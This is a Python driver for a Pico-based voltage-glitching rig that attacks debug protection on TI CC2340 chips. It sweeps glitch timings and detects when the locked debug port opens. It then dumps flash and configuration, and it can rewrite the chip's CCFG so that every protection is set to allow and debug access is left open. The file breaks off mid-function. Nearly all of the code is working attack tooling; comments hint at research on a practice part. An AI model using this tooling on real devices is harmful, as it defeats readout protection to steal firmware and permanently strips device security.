#!/usr/bin/env python3
# glitch_host.py - PC-side driver for the CC2340 Pico voltage glitcher.
#
# Loop per attempt:
#   1. Pico ('P'): load the glitch pulse(s) (offset/width in 4 ns samples).
#   2. Pico ('F'): reset the target and fire the crowbar at the swept offset.
#                  t0 = nRST release; target is left powered + running.
#   3. J-Link (pylink, raw CoreSight, NO core reset): read CFG-AP BOOTSTA and
#      probe the AHB-AP. AHB-AP responding == the glitch opened debug == HIT.
#
# The J-Link must be wired to the target's SWDIO/SWCLK/GND ONLY. Its RESET pin
# must be LEFT DISCONNECTED - the Pico owns nRST so the glitch stays
# deterministic, and we must NOT let the probe reset the core (that would
# re-lock a successful attempt). We therefore never call jl.connect() (which on
# CC2340 does a SEC-AP RSTCTL reset); we bring the DP up with coresight_configure
# and do raw AP/DP register access.
#
# Facts baked in (from the TI targetdb / boot-ROM RE, see findings doc):
#   AP indices : AHB-AP = APSEL 0, CFG-AP = APSEL 1, SEC-AP = APSEL 2
#   DP SELECT  : (APSEL << 24) | (APBANKSEL << 4)
#   CFG-AP     : DEVICESTATUS @ offset 0x0C (bank0, AP reg 3)
#                BOOTSTA = (DEVICESTATUS >> 8) & 0xFF
#   AHB-AP     : IDR @ bank 0xF reg3 ; MEM-AP CSW/TAR/DRW = reg 0/1/3 bank0
#   timebase   : Pico 250 MHz, 1 sample = 4 ns
#
# Deps: pip install pyserial pylink-square
#
# Example:
#   ./glitch_host.py --port /dev/ttyACM0 \
#       --start-ns 30000 --stop-ns 70000 --step-ns 100 \
#       --width-ns 40 --dual-gap-ns 1500 --repeat 3 --csv sweep.csv
#
import sys, time, csv, argparse, struct

SAMPLE_NS = 4.0            # 250 MHz, clkdiv 1
def ns_to_samp(ns): return max(0, int(round(ns / SAMPLE_NS)))

# ------------------------------------------------------------------ Pico link
class Pico:
    def __init__(self, port, baud=115200, timeout=2.0):
        import serial
        self.ser = serial.Serial(port, baud, timeout=timeout)
        time.sleep(0.2)
        # Drain anything the Pico wrote before we connected: stale bytes from a
        # prior run that timed out host-side will otherwise show up as the next
        # command's "reply" and confuse everything.
        self.ser.reset_input_buffer()
        self.drain_stale()

    def drain_stale(self, max_ms=200):
        """Read and discard everything currently queued, plus anything that
        arrives in the next `max_ms` ms. Useful when the Pico might still be
        finishing a long operation from a previous host invocation."""
        import time as _t
        self.ser.timeout = 0.05
        t0 = _t.time()
        got_any = True
        while got_any and (_t.time() - t0) * 1000 < max_ms:
            got_any = bool(self.ser.read(4096))
        self.ser.timeout = 2.0

    def _reply(self, timeout_s=3.0):
        # firmware replies always end with '.'
        buf = bytearray()
        t0 = time.time()
        while time.time() - t0 < timeout_s:
            b = self.ser.read(1)
            if not b:
                continue
            if b == b'.':
                return bytes(buf)
            buf += b
        raise TimeoutError("no '.' reply from Pico (got %r)" % bytes(buf))

    def cmd(self, c, timeout_s=3.0):
        self.ser.write(c)
        return self._reply(timeout_s=timeout_s)

    def ping(self):   return self.cmd(b'v')
    def idle(self):   return self.cmd(b'I')
    def off(self):    return self.cmd(b'O')
    def reset(self):  return self.cmd(b'R')
    def por(self):    return self.cmd(b'C')

    def set_timings(self, reset_assert_us, power_off_us, power_on_us):
        self.ser.write(b'T' + struct.pack('>III', reset_assert_us, power_off_us, power_on_us))
        return self._reply()

    def set_swd_speed(self, half_pad):
        """Set the SWD SWCLK half-period padding ('w'). 0 = fastest bit-bang;
        larger = slower. ~4000 ≈ the old 10 kHz logic-analyser capture speed."""
        self.ser.write(b'w' + struct.pack('>H', half_pad & 0xFFFF))
        return self._reply()

    def set_bringup_ms(self, ms):
        """Set the SWD bring-up settle in ms ('b'): the delay before the first
        IDCODE attempt in swd_dp_bringup. Default 1000; lower it for fast
        sweeps where the target is already settled (3 bring-ups per 'J' shot)."""
        self.ser.write(b'b' + struct.pack('>H', ms & 0xFFFF))
        return self._reply()

    def swd_tune_probe(self, clkdiv, ntrials, timeout_s=30.0):
        """One SWD reliability probe at a given PIO clkdiv ('y'). Returns
        (ok, n, idcode, br): matches / trials, last DPIDR, bring-up code."""
        import re
        cd16 = int(round(clkdiv * 16)) & 0xFFFF
        self.ser.write(b'y' + struct.pack('>HH', cd16, ntrials & 0xFFFF))
        reply = self._reply(timeout_s=timeout_s)
        m = re.match(rb'y(\d+)/(\d+) IDCODE=([0-9A-Fa-f]{8}) BR=(-?\d+)', reply)
        if not m:
            raise ValueError("bad y reply %r" % reply)
        return int(m.group(1)), int(m.group(2)), int(m.group(3), 16), int(m.group(4))

    def tune_swd_pio(self, cd_min=1.0, cd_max=20.0, cd_step=0.5, trials=100, margin=1.3):
        """Find the fastest stable PIO SWD clkdiv. Sweeps clkdiv slow->fast; a
        step passes only if all `trials` DPIDR reads match. The fastest passing
        clkdiv is scaled by `margin` (>=1, backs off for safety) and applied.
        Returns the applied clkdiv, or None if nothing passed."""
        self.set_transport(True, cd_max)         # start at the safe (slow) end
        best = None
        cd = cd_max
        print("[tune] sweeping clkdiv %.2f -> %.2f step %.2f, %d trials/step"
              % (cd_max, cd_min, cd_step, trials))
        while cd >= cd_min - 1e-9:
            try:
                ok, n, idc, br = self.swd_tune_probe(cd, trials)
            except (TimeoutError, ValueError) as e:
                ok, n, idc, br = 0, trials, 0, -99
            passed = (br == 0 and ok == n)
            mhz = 250.0 / (5.0 * cd)
            print("[tune] clkdiv=%6.3f (~%5.2f MHz)  %3d/%-3d  IDCODE=%08X BR=%-3d  %s"
                  % (cd, mhz, ok, n, idc, br, "PASS" if passed else "FAIL"), flush=True)
            if passed:
                best = cd
            elif best is not None:
                break                            # had a passing region, now failing faster -> stop
            cd -= cd_step
        if best is None:
            print("[tune] nothing passed - raise --tune-clkdiv-max, or PIO timing/wiring "
                  "needs a scope check (try bit-bang to confirm the link).")
            return None
        rec = best * margin
        self.set_transport(True, rec)
        print("[tune] fastest stable clkdiv=%.3f (~%.2f MHz); applied %.3f (x%.2f margin, ~%.2f MHz)."
              % (best, 250.0/(5.0*best), rec, margin, 250.0/(5.0*rec)))
        return rec

    def set_transport(self, pio, clkdiv=None):
        """Select the SWD transport ('p'). pio=False -> bit-bang (default),
        True -> PIO. clkdiv (float) sets the PIO bit rate (~250 MHz/(5*clkdiv),
        e.g. 12.5 ≈ 4 MHz); None keeps the firmware's current value. Reply
        'p0'/'p1' confirms the active transport."""
        cd16 = int(round((clkdiv or 0) * 16)) & 0xFFFF
        self.ser.write(b'p' + struct.pack('>BH', 1 if pio else 0, cd16))
        return self._reply()

    def set_pulses(self, pulses_samp):
        # pulses_samp: list of (offset_samples, width_samples)
        pkt = b'P' + bytes([len(pulses_samp)])
        for off, w in pulses_samp:
            pkt += struct.pack('>IH', off & 0xFFFFFFFF, w & 0xFFFF)
        self.ser.write(pkt)
        return self._reply()

    def fire(self, power_cycle=False):
        self.ser.write(b'F' + bytes([1 if power_cycle else 0]))
        return self._reply()

    def sweep_charapp(self, off_min, off_max, off_step,
                      w_min, w_max, w_step,
                      settle_ms, edge_timeout_ms, repeats=1):
        """Kick off a charapp-referenced 2D sweep (offset x width x repeats).
        Loop order: outer = offset, middle = width, inner = repeat. After this,
        call read_shot() + ack_shot() in a loop until read_shot() returns None.
        Each combo contributes `repeats` consecutive shots."""
        pkt = b'S' + struct.pack('>IIIHHHHHH',
                                 off_min  & 0xFFFFFFFF,
                                 off_max  & 0xFFFFFFFF,
                                 off_step & 0xFFFFFFFF,
                                 w_min  & 0xFFFF,
                                 w_max  & 0xFFFF,
                                 w_step & 0xFFFF,
                                 settle_ms       & 0xFFFF,
                                 edge_timeout_ms & 0xFFFF,
                                 repeats         & 0xFFFF)
        self.ser.write(pkt)

    def read_shot(self):
        """Blocking read of one sweep response frame.
        Returns (offset_samp, width_samp, flags) for an 'S' frame, or None when
        Pico sends the terminating 'D.'. Raises on malformed data."""
        hdr = self.ser.read(1)
        if hdr == b'D':
            # drain the terminating '.'
            self.ser.read(1)
            return None
        if hdr != b'S':
            raise ValueError("expected 'S' or 'D', got %r" % hdr)
        o_hex = self.ser.read(8).decode('ascii')
        w_hex = self.ser.read(4).decode('ascii')
        f_hex = self.ser.read(2).decode('ascii')
        dot   = self.ser.read(1)
        if dot != b'.':
            raise ValueError("missing '.' terminator after S frame")
        return int(o_hex, 16), int(w_hex, 16), int(f_hex, 16)

    def ack_shot(self):
        """ACK a shot: Pico then PORs the target and advances to the next width."""
        self.ser.write(b'K')

    def saci_probe(self, timeout_s=60.0):
        """Fire the Pico-driven SACI read-only probe suite ('Z').

        Runs saci_probe.py probes 1-5 over the Pico's own SWD lines instead of
        the J-Link: NOP, GET_DIE_ID, REQ_PWD_ID, GET_CCFG_USER_REC and a
        VERIFY_MAIN blank-check of sector 0. All read-only and repeatable.
        Returns the raw ASCII reply (IDCODE / ARM / NOP / DIE / PWD / CCFG /
        VBLK0 fields).

        First call after a cold target POR can take 15-25 seconds while the
        Pico's swd_dp_bringup burns through its retry rounds + sleeps waiting
        for the target DP to come out of shutdown. Subsequent calls are fast
        (DP stays live).
        """
        return self.cmd(b'Z', timeout_s=timeout_s)

    def blank_sweep(self, timeout_s=180.0):
        """Pico-driven VERIFY_MAIN blank-check of all 256 main sectors ('B').

        saci_probe.py Probe 5b, read-only. Returns the raw ASCII reply with
        blank / !blank / denied / err counts and the first blank sector index.
        Slow: 256 sectors at the 10 kHz bit-bang SWD clock take ~10-20 s.
        """
        return self.cmd(b'B', timeout_s=timeout_s)

    def tools_client(self, timeout_s=30.0):
        """Pico-driven SACI TOOLS_CLIENT tier probe, then EXIT if not promoted
        ('G'). saci_probe.py Probe 7. STATE-CHANGING: on success the chip is
        left in TOOLS tier (clears at POR), after which ahb_probe() should read
        a non-zero IDR. Returns the raw ASCII reply.
        """
        return self.cmd(b'G', timeout_s=timeout_s)

    def ahb_probe(self, timeout_s=30.0):
        """Pico-driven AHB-AP probe over SWD ('A'). Brings up the DP and reads
        the AHB-AP IDR; if alive, also reads CPUID (0xE000ED00) and VTOR
        (0xE000ED08). A non-zero IDR means the core memory bus is open (debug
        unlocked, or a glitch opened it). Returns the raw ASCII reply.
        """
        return self.cmd(b'A', timeout_s=timeout_s)

    def read_flash(self, addr, nwords, timeout_s=10.0):
        """Read up to 64 words of memory/flash via the AHB-AP ('L'). The DP must
        already be up (call ahb_probe()/tools_client() first). Returns
        (status, fault_idx, words):
          status   : 'O' ok, 'I' isolated (region firewalled), 'E' SWD error
          fault_idx: word index where isolation started (only for 'I')
          words    : list of ints (empty on 'E'); isolated words read back 0.
        """
        nwords = max(1, min(64, int(nwords)))
        self.ser.write(b'L' + struct.pack('>IB', addr & 0xFFFFFFFF, nwords))
        reply = self._reply(timeout_s=timeout_s)      # without trailing '.'
        if len(reply) < 8 or reply[0:1] != b'L':
            raise ValueError("bad L reply %r" % reply)
        st        = chr(reply[1])
        fault_idx = int(reply[2:6], 16)
        n         = int(reply[6:8], 16)
        body      = reply[8:]
        words = ([int(body[i*8:(i+1)*8], 16) for i in range(n)]
                 if st != 'E' else [])
        return st, fault_idx, words

    def dump_flash(self, start, length, out, chunk=64, progress=True):
        """Dump `length` bytes from `start` via the AHB-AP into file `out`
        (little-endian). Returns (ok, isolated_at):
          ok          : False only on an SWD transport error
          isolated_at : byte address where the region became isolated, or None.
        Valid bytes read before an isolation boundary are still written.
        start and length must be 4-byte aligned.
        """
        if start % 4 or length % 4:
            raise ValueError("start and length must be 4-byte aligned")
        words_total = length // 4
        isolated_at = None
        with open(out, "wb") as fh:
            w = 0
            while w < words_total:
                nw = min(chunk, words_total - w)
                a  = start + w * 4
                st, fidx, words = self.read_flash(a, nw)
                if st == 'E':
                    return False, isolated_at
                valid = fidx if (st == 'I') else nw
                for i in range(valid):
                    fh.write(struct.pack('<I', words[i]))
                if st == 'I':
                    isolated_at = a + valid * 4
                    return True, isolated_at
                w += nw
                if progress and (w % (chunk * 16) == 0):
                    print("  ... 0x%06X / 0x%06X" % (w * 4, length))
        return True, isolated_at

    def path2_shot(self, offset_samp, width_samp, settle_ms=200):
        """Fire a Pico-driven Path-2 shot (Stage 2).

        POR target, bring up DP, SACI-arm, send TOOLS_CLIENT, fire glitch,
        probe AHB-AP IDR. Returns the raw ASCII reply.
        """
        self.ser.write(b'Q' + struct.pack('>IHH',
                                          offset_samp & 0xFFFFFFFF,
                                          width_samp  & 0xFFFF,
                                          settle_ms   & 0xFFFF))
        return self._reply()

    def glitch_pipeline(self, offset_samp, width_samp, settle_ms=200, timeout_s=30.0,
                        cmd=b'K'):
        """Full one-shot glitch pipeline: POR -> SWD connect -> enter SACI ->
        arm wavetable -> send TOOLS_CLIENT -> fire -> probe the AHB-AP -> read
        flash word 0. Returns the raw ASCII reply; it ends with 'OPEN=1' when the
        glitch opened the memory bus. offset/width are in 4 ns samples.

        cmd selects the fire anchor:
          b'K' (send-anchored, default) fires off our own 0x17 send -- a
               jitter-free Pico-emitted SWD edge; offset is dead-reckoned through
               the deterministic ROM path to the FLBLCK ldr. Use the ROM-cycle
               offset here.
          b'J' (response-anchored) fires when the mailbox RX-ready bit is polled
               high; the poll quantises to a whole AP read (~us of jitter)."""
        self.ser.write(cmd + struct.pack('>IHH',
                                         offset_samp & 0xFFFFFFFF,
                                         width_samp  & 0xFFFF,
                                         settle_ms   & 0xFFFF))
        return self._reply(timeout_s=timeout_s)

    def scope_test(self, width_us=10):
        # start the 50 Hz GP16 pulse train (forever). Stop with stop_scope().
        self.ser.write(b'X' + struct.pack('>HH', width_us & 0xFFFF, 0))

    def stop_scope(self):
        self.ser.write(b'z')         # any byte stops the loop; firmware then sends 'X.'
        return self._reply()

    def prog_ccfg(self, ccfg_bytes, timeout_s=15.0):
        """DESTRUCTIVE: SACI PROG_CCFG a full 2048-byte CCFG image to 0x4E020000.

        ccfg_bytes must be EXACTLY 2048 bytes with all four part-CRCs correct —
        see make_unlocked_ccfg() / recompute_ccfg_crcs(). The target's CURRENT
        CCFG must already permit flash programming; the caller is expected to
        have verified that from the dump.

        Returns (ok, result_byte) where ok=True means SACI reported SUCCESS
        (0x00). Non-zero result_byte is the SACI result code (see
        saci-tools/verify_ccfg.py RESULTS table). ok=False with result_byte=None
        means a serial-transport failure before any reply was parsed.
        """
        import re
        if len(ccfg_bytes) != 2048:
            raise ValueError("CCFG must be exactly 2048 bytes (got %d)" % len(ccfg_bytes))
        self.ser.write(b'W' + ccfg_bytes)
        reply = self._reply(timeout_s=timeout_s)
        m = re.match(rb'W([OT])([0-9A-Fa-f]{2})\.?', reply)
        if not m:
            return False, None
        return (m.group(1) == b'O' and m.group(2) == b'00'), int(m.group(2), 16)

    def close(self):
        try: self.ser.close()
        except Exception: pass

# ---------------- CCFG unlock helpers (standalone; no J-Link / no Pico needed)

# CCFG part ranges per CC2340 TRM §9.2 Table 9-2 and
# saci-tools/verify_ccfg.py. Each tuple is (data_ofs, data_len, crc_ofs).
CCFG_CRC_PARTS = [
    (0x000, 0x00C, 0x00C),                  # bootCfg
    (0x010, 0x74C - 0x010, 0x74C),          # central (permissions @ 0x18 lives here)
    (0x750, 0x7CC - 0x750, 0x7CC),          # userRec
    (0x7D0, 0x7FC - 0x7D0, 0x7FC),          # debugCfg (authorization @ 0x7D0, allowBldr @ 0x7D1)
]

# Field offsets touched by the unlock. See writeup/BLOGPOST.md.
CCFG_OFS_PERMISSIONS   = 0x018
CCFG_OFS_AUTHORIZATION = 0x7D0
CCFG_OFS_ALLOW_BLDR    = 0x7D1

CCFG_PERM_UNLOCKED       = 0xAAAAAAAA  # all eight permission nibbles = ALLOW
CCFG_DEBUG_AUTH_OPEN     = 0x5A         # debugCfg.authorization = OPEN (no password, no FORBID)
CCFG_ALLOW_BLDR_OPEN     = 0x5A         # debugCfg.allowBldr = ALLOW

# allowFlashProgram is the 7th nibble of permissions (bits 24..27, nibble index 6
# counting from the LSB in the 32-bit word). The ROM check accepts any nibble
# whose high bit set matches the ALLOW signature; 0xA = ALLOW, 0x0 = FORBID.
def ccfg_allow_flash_program(ccfg_bytes):
    perm = struct.unpack_from("<I", ccfg_bytes, CCFG_OFS_PERMISSIONS)[0]
    return ((perm >> 24) & 0xF) == 0xA

def recompute_ccfg_crcs(ccfg_bytes):
    """Return a bytes copy with all four part-CRCs recomputed in place.
    Uses the standard IEEE 802.3 CRC-32 (what the ROM validator expects, and
    what zlib.crc32 / binascii.crc32 compute)."""
    import zlib
    b = bytearray(ccfg_bytes)
    for ds, dl, co in CCFG_CRC_PARTS:
        crc = zlib.crc32(bytes(b[ds:ds + dl])) & 0xFFFFFFFF
        struct.pack_into("<I", b, co, crc)
    return bytes(b)

def make_unlocked_ccfg(current_ccfg):
    """Return a modified-CCFG bytes image that, if flashed and booted, leaves
    debug fully open. permissions -> 0xAAAAAAAA (all ALLOW), debugCfg
    authorization -> OPEN, allowBldr -> ALLOW. All other fields (incl. the
    appVtor, bootCfg data, userRec) are preserved from the input. CRCs are
    recomputed."""
    if len(current_ccfg) != 2048:
        raise ValueError("CCFG must be exactly 2048 bytes (got %d)" % len(current_ccfg))
    b = bytearray(current_ccfg)
    struct.pack_into("<I", b, CCFG_OFS_PERMISSIONS, CCFG_PERM_UNLOCKED)
    b[CCFG_OFS_AUTHORIZATION] = CCFG_DEBUG_AUTH_OPEN
    b[CCFG_OFS_ALLOW_BLDR]    = CCFG_ALLOW_BLDR_OPEN
    return recompute_ccfg_crcs(bytes(b))

def diff_ccfg(before, after, limit=24):
    """Yield (ofs, before_byte, after_byte) for each differing byte, up to limit."""
    n = 0
    for i in range(min(len(before), len(after))):
        if before[i] != after[i]:
            yield (i, before[i], after[i])
            n += 1
            if n >= limit: return

# --------------------------------------------------------------- J-Link probe
# DP regs
DP_ABORT    = 0     # write: ABORT (clears sticky errors)
DP_CTRLSTAT = 1
DP_SELECT   = 2
# ABORT bits: STKCMPCLR|STKERRCLR|WDERRCLR|ORUNERRCLR = clear everything sticky
DP_ABORT_CLEAR_ALL = 0x1E
# SELECT helpers
def SEL(apsel, apbank=0): return (apsel << 24) | ((apbank & 0xF) << 4)
AHB_AP, CFG_AP, SEC_AP = 0, 1, 2

class Classifier:
    """Read-only, non-resetting target probe over SWD via a J-Link."""
    def __init__(self, device="CC2340R5", speed=4000, serial_no=None):
        import pylink
        self.pylink = pylink
        self.device = device
        self.speed = speed
        self.serial_no = serial_no
        self.jl = pylink.JLink()
        self.up = False

    def open(self):
        self.jl.open(serial_no=self.serial_no)
        self.jl.set_tif(self.pylink.enums.JLinkInterfaces.SWD)
        self.jl.set_speed(self.speed)
        self.up = False

    def ensure_dp(self):
        # Bring the DP up ONLY if it isn't already. This is the ONLY SWD line
        # reset in the whole run. A line reset resets the DEBUG PORT, not the
        # Cortex-M0+ core, so it does not re-lock a hit. After this, the Pico's
        # nRST pulses re-boot the CORE while the DP (debug power domain) stays
        # alive, so per-shot classification needs AP READS ONLY - never another
        # line reset, never connect(), never a SEC-AP RSTCTL write (the only
        # SWD ops that actually reset the CC2340 core).
        if self.up:
            return
        self.jl.coresight_configure(perform_tif_init=True)
        # Clear any sticky DP errors left behind by the previous shot's POR.
        # If STKERR/ORUNERR is latched, subsequent AP writes come back as
        # "Not supported by current CPU + target interface combination."
        try:
            self.jl.coresight_write(DP_ABORT, DP_ABORT_CLEAR_ALL, ap=False)
        except Exception:
            pass
        self.jl.coresight_write(DP_CTRLSTAT, 0x50000000, ap=False)   # CDBG/CSYS PWRUPREQ
        for _ in range(200):
            if (self.jl.coresight_read(DP_CTRLSTAT, ap=False) & 0xA0000000) == 0xA0000000:
                break
        self.up = True

    def invalidate(self):
        # call after a target power-cycle: the DP was torn down with the chip
        self.up = False

    def _ap_rd(self, apsel, reg, apbank=0):
        self.jl.coresight_write(DP_SELECT, SEL(apsel, apbank), ap=False)
        # the J-Link DLL resolves the posted AP read internally (reads RDBUFF),
        # so one coresight_read returns the current value.
        return self.jl.coresight_read(reg, ap=True)

    def bootsta(self):
        devstat = self._ap_rd(CFG_AP, 3)          # CFG-AP DEVICESTATUS @0x0C
        return (devstat >> 8) & 0xFF, devstat

    def ahb_probe(self):
        """Return (live, idr, word0). live == AHB-AP answered == debug open.

        A FIREWALLED AHB-AP (locked part) does not fault - it returns all-zeros
        for IDR and for every MEM-AP read (verified on hardware: locked IDR=0x0,
        MEM=0x0; open IDR=0x84770001, MEM=real data). So "live" requires a
        genuinely non-zero, non-0xFFFFFFFF value, not merely a non-exception."""
        idr = None
        try:
            idr = self._ap_rd(AHB_AP, 3, apbank=0xF)   # AHB-AP IDR
        except Exception:
            idr = None
        word0 = None
        try:
            # MEM-AP read of flash @0x0 (word): CSW, TAR, DRW. On our locked
            # practice part this is the stub-app SP (0x20007F00) when open, 0 when firewalled.
            self.jl.coresight_write(DP_SELECT, SEL(AHB_AP, 0), ap=False)
            self.jl.coresight_write(0, 0x23000002, ap=True)   # CSW: 32-bit, no auto-inc
            self.jl.coresight_write(1, 0x00000000, ap=True)   # TAR = 0x0
            word0 = self.jl.coresight_read(3, ap=True)        # DRW
        except Exception:
            word0 = None
        def real(v): return v not in (None, 0x00000000, 0xFFFFFFFF)
        live = real(idr) or real(word0)
        return live, idr, word0

    def classify(self):
        try:
            self.ensure_dp()                 # line reset once; then AP reads only
            bsta, devstat = self.bootsta()
            live, idr, w0 = self.ahb_probe()
            return dict(ok=True, bootsta=bsta, devstatus=devstat,
                        ahb_live=live, ahb_idr=idr, flash0=w0)
        except Exception as e:
            self.up = False                  # force a fresh bring-up next time
            return dict(ok=False, err=str(e), bootsta=None, ahb_live=False,
                        devstatus=None, ahb_idr=None, flash0=None)

    def mem_write32(self, addr, value):
        """AHB-AP word write with no auto-increment."""
        self.jl.coresight_write(DP_SELECT, SEL(AHB_AP, 0), ap=False)
        self.jl.coresight_write(0, 0x23000002, ap=True)   # CSW: 32-bit, no inc
        self.jl.coresight_write(1, addr & 0xFFFFFFFF, ap=True)
        self.jl.coresight_write(3, value & 0xFFFFFFFF, ap=True)

    def mem_read32(self, addr):
        """AHB-AP word read with no auto-increment."""
        self.jl.coresight_write(DP_SELECT, SEL(AHB_AP, 0), ap=False)
        self.jl.coresight_write(0, 0x23000002, ap=True)
        self.jl.coresight_write(1, addr & 0xFFFFFFFF, ap=True)
        return self.jl.coresight_read(3, ap=True)

    def halt_core(self):
        """Write DHCSR (0xE000EDF0) with C_DEBUGEN + C_HALT + DBGKEY so the
        g_result SRAM block can't be overwritten mid-read. POR releases this."""
        self.ensure_dp()
        self.mem_write32(0xE000EDF0, 0xA05F0003)

    def read_result_block(self, base=0x20001000):
        """Read the 5-word result block laid out by empty.c / lpf3_nortos.cmd:
        {RESULT, DONE, EXPECT, RUNS, TEST}."""
        self.ensure_dp()
        r = self.mem_read32(base + 0x00)
        d = self.mem_read32(base + 0x04)
        e = self.mem_read32(base + 0x08)
        n = self.mem_read32(base + 0x0C)
        t = self.mem_read32(base + 0x10)
        return dict(result=r, done=d, expect=e, runs=n, test=t)

    def close(self):
        try: self.jl.close()
        except Exception: pass

BOOTSTA_NAMES = {
    0x00:"RESET",0x01:"COLD_BOOT",0x02:"SRAM_REP_DONE",0x03:"GENERAL_TRIMS",
    0x20:"ENTERED_SACI",0x36:"WAIT_SWD_DISC",0x37:"EXITED_SACI",0x38:"WAITLOOP_DBG",
    0x3E:"FAIL_SRAM_REPAIR",0x3F:"FAULT_HANDLER",0x80:"BLDR_MODE",0xC0:"APP_MODE",
    0xC1:"APP_WAITLOOP_DBG",0xC2:"BLDR_START_INIT",0xFD:"APP_FAIL_NOAPP",
    0xFE:"APP_FAIL_XFER",0xFF:"APP_FAULT",
}
def bname(b): return BOOTSTA_NAMES.get(b, "0x%02X" % b) if b is not None else "??"

# Terminal fault states, plus "stuck in very early boot" => the glitch wedged
# the core (possibly a PMU_01 lock-up: ~2.25 mA, NOT clearable by nRST - only a
# VDDS < 1.0 V POR recovers it, which also tears the DP down).
FAULT_BOOTSTA = {0x3E, 0x3F, 0xFD, 0xFE, 0xFF}
def is_crash(r):
    if not r["ok"]:              # probe couldn't even read CFG-AP => chip wedged
        return True
    b = r["bootsta"]
    if b is None:
        return True
    if b in FAULT_BOOTSTA:
        return True
    if b <= 0x03:               # stuck before boot progressed (RESET..GENERAL_TRIMS)
        return True
    return False

def recover(pico, cls, tries=3):
    """POR the target (VDDS<1.0V) and re-establish the SWD DP. Returns True if
    the chip comes back to a sane boot."""
    for k in range(tries):
        print("  [recover] crash -> POR (power-cycle) + DP re-init, try %d/%d" % (k+1, tries))
        pico.por()                       # 'C': dip VDDS<1.0V then back; leaves running
        if cls is None:
            return True
        cls.invalidate()                 # DP died with the chip -> force re-bring-up
        time.sleep(0.05)
        r = cls.classify()               # ensure_dp() re-runs the one line reset
        if not is_crash(r):
            print("  [recover] back up: BOOTSTA=%s" % bname(r["bootsta"]))
            return True
    print("  [recover] STILL crashed after %d PORs. If it's a PMU_01 hang,"
          " increase --poff-us so VDDS actually dips < 1.0 V (bulk cap too big?)." % tries)
    return False

# --------------------------------------------------------- pipeline helpers
def parse_pipeline_reply(reply):
    """Parse a 'J' pipeline reply string into a dict. Fields that weren't
    reached (e.g. after DP=FAIL) stay None."""
    import re
    d = {"raw": reply, "dp_ok": True, "arm_ok": True, "tx_ok": True,
         "fired": None, "idr": None, "flash0": None, "flash0_rc": None,
         "open": ("OPEN=1" in reply), "fail": None}
    for tag, key in (("DP", "dp_ok"), ("ARM", "arm_ok"), ("TX", "tx_ok")):
        m = re.search(tag + r"=FAIL\((-?\d+)\)", reply)
        if m:
            d[key] = False
            d["fail"] = "%s=%s" % (tag, m.group(1))
    m = re.search(r"FIRE=(\d)", reply);                 d["fired"]  = (m.group(1) == "1") if m else None
    m = re.search(r"IDR=([0-9A-Fa-f]{8})", reply);      d["idr"]    = int(m.group(1), 16) if m else None
    m = re.search(r"FLASH0=([0-9A-Fa-f]{8})\((-?\d+)\)", reply)
    if m:
        d["flash0"]    = int(m.group(1), 16)
        d["flash0_rc"] = int(m.group(2))
    return d


def pipeline_dump(pico, args, tag=""):
    """Dump main flash + CCFG after an OPEN. Returns True if flash read OK."""
    print("[pipeline]%s *** AHB-AP OPEN *** reading flash + CCFG" % tag)
    ok, iso = pico.dump_flash(0x0, args.pipeline_flash_len, args.pipeline_flash)
    print("[pipeline] flash -> %s  ok=%s isolated_at=%s"
          % (args.pipeline_flash, ok, (hex(iso) if iso is not None else None)))
    okc, isoc = pico.dump_flash(0x4E020000, 0x800, args.pipeline_ccfg)
    print("[pipeline] ccfg  -> %s  ok=%s isolated_at=%s"
          % (args.pipeline_ccfg, okc, (hex(isoc) if isoc is not None else None)))

    # Optional post-dump destructive unlock. Runs only if BOTH dumps succeeded
    # (we need a complete current CCFG to build the modified one).
    if getattr(args, "unlock_after_open", False) and ok and okc and isoc is None:
        pipeline_unlock_ccfg(pico, args)
    return ok


# ---------------- destructive post-dump CCFG unlock -----------------------

def pipeline_unlock_ccfg(pico, args):
    """Read the dumped CCFG, build an 'everything ALLOW + debug OPEN' CCFG with
    correct CRCs, and (if --unlock-confirm is set) PROG_CCFG it back. Default is
    DRY RUN: print the diff and the first bytes of the new image, do not write.

    This function assumes it is called after a glitch + dump succeeded: the Pico
    is still in TOOLS tier on an unlocked AHB-AP, and the on-chip CCFG is what
    was just dumped to disk."""
    try:
        with open(args.pipeline_ccfg, "rb") as fh:
            current = fh.read()
    except OSError as e:
        print("[unlock] cannot read dumped CCFG %s: %s" % (args.pipeline_ccfg, e))
        return
    if len(current) != 2048:
        print("[unlock] dumped CCFG is %d B (expected 2048) — refusing" % len(current))
        return
    if not ccfg_allow_flash_program(current):
        perm = struct.unpack_from("<I", current, CCFG_OFS_PERMISSIONS)[0]
        print("[unlock] current CCFG.permissions=0x%08X — allowFlashProgram nibble is not ALLOW; "
              "SACI PROG_CCFG would be denied. Skipping." % perm)
        return
    new_ccfg = make_unlocked_ccfg(current)

    diffs = list(diff_ccfg(current, new_ccfg, limit=32))
    print("[unlock] permission/debug/CRC changes (byte offset: before -> after, up to 32):")
    for ofs, b, a in diffs:
        tag = ""
        if ofs == CCFG_OFS_PERMISSIONS or (CCFG_OFS_PERMISSIONS < ofs < CCFG_OFS_PERMISSIONS + 4):
            tag = "  <- permissions"
        elif ofs == CCFG_OFS_AUTHORIZATION:
            tag = "  <- debugCfg.authorization"
        elif ofs == CCFG_OFS_ALLOW_BLDR:
            tag = "  <- debugCfg.allowBldr"
        elif any(ofs == co or co < ofs < co + 4 for _, _, co in CCFG_CRC_PARTS):
            tag = "  <- part CRC32"
        print("  0x%03X: 0x%02X -> 0x%02X%s" % (ofs, b, a, tag))

    perm_before = struct.unpack_from("<I", current,  CCFG_OFS_PERMISSIONS)[0]
    perm_after  = struct.unpack_from("<I", new_ccfg, CCFG_OFS_PERMISSIONS)[0]
    print("[unlock] permissions:  0x%08X -> 0x%08X" % (perm_before, perm_after))
    print("[unlock] debugCfg authorization=0x%02X allowBldr=0x%02X"
          % (new_ccfg[CCFG_OFS_AUTHORIZATION], new_ccfg[CCFG_OFS_ALLOW_BLDR]))

    if args.unlock_save:
        with open(args.unlock_save, "wb") as fh:
            fh.write(new_ccfg)
        print("[unlock] modified CCFG written to %s (%d B)" % (args.unlock_save, len(new_ccfg)))

    if not args.unlock_confirm:
        print("[unlock] DRY RUN — target NOT modified. Re-run with --unlock-confirm to write back.")
        return

    print("[unlock] *** DESTRUCTIVE *** sending SACI PROG_CCFG to target...")
    ok, res = pico.prog_ccfg(new_ccfg)
    if res is None:
        print("[unlock] no parseable reply from Pico (serial timeout)")
    else:
        rc_names = {0x00: "SUCCESS", 0x81: "INVALID_ADDRESS", 0x82: "INVALID_LENGTH",
                    0x83: "INVALID_KEY", 0x86: "NOT_ALLOWED", 0x87: "CRC32_MISMATCH"}
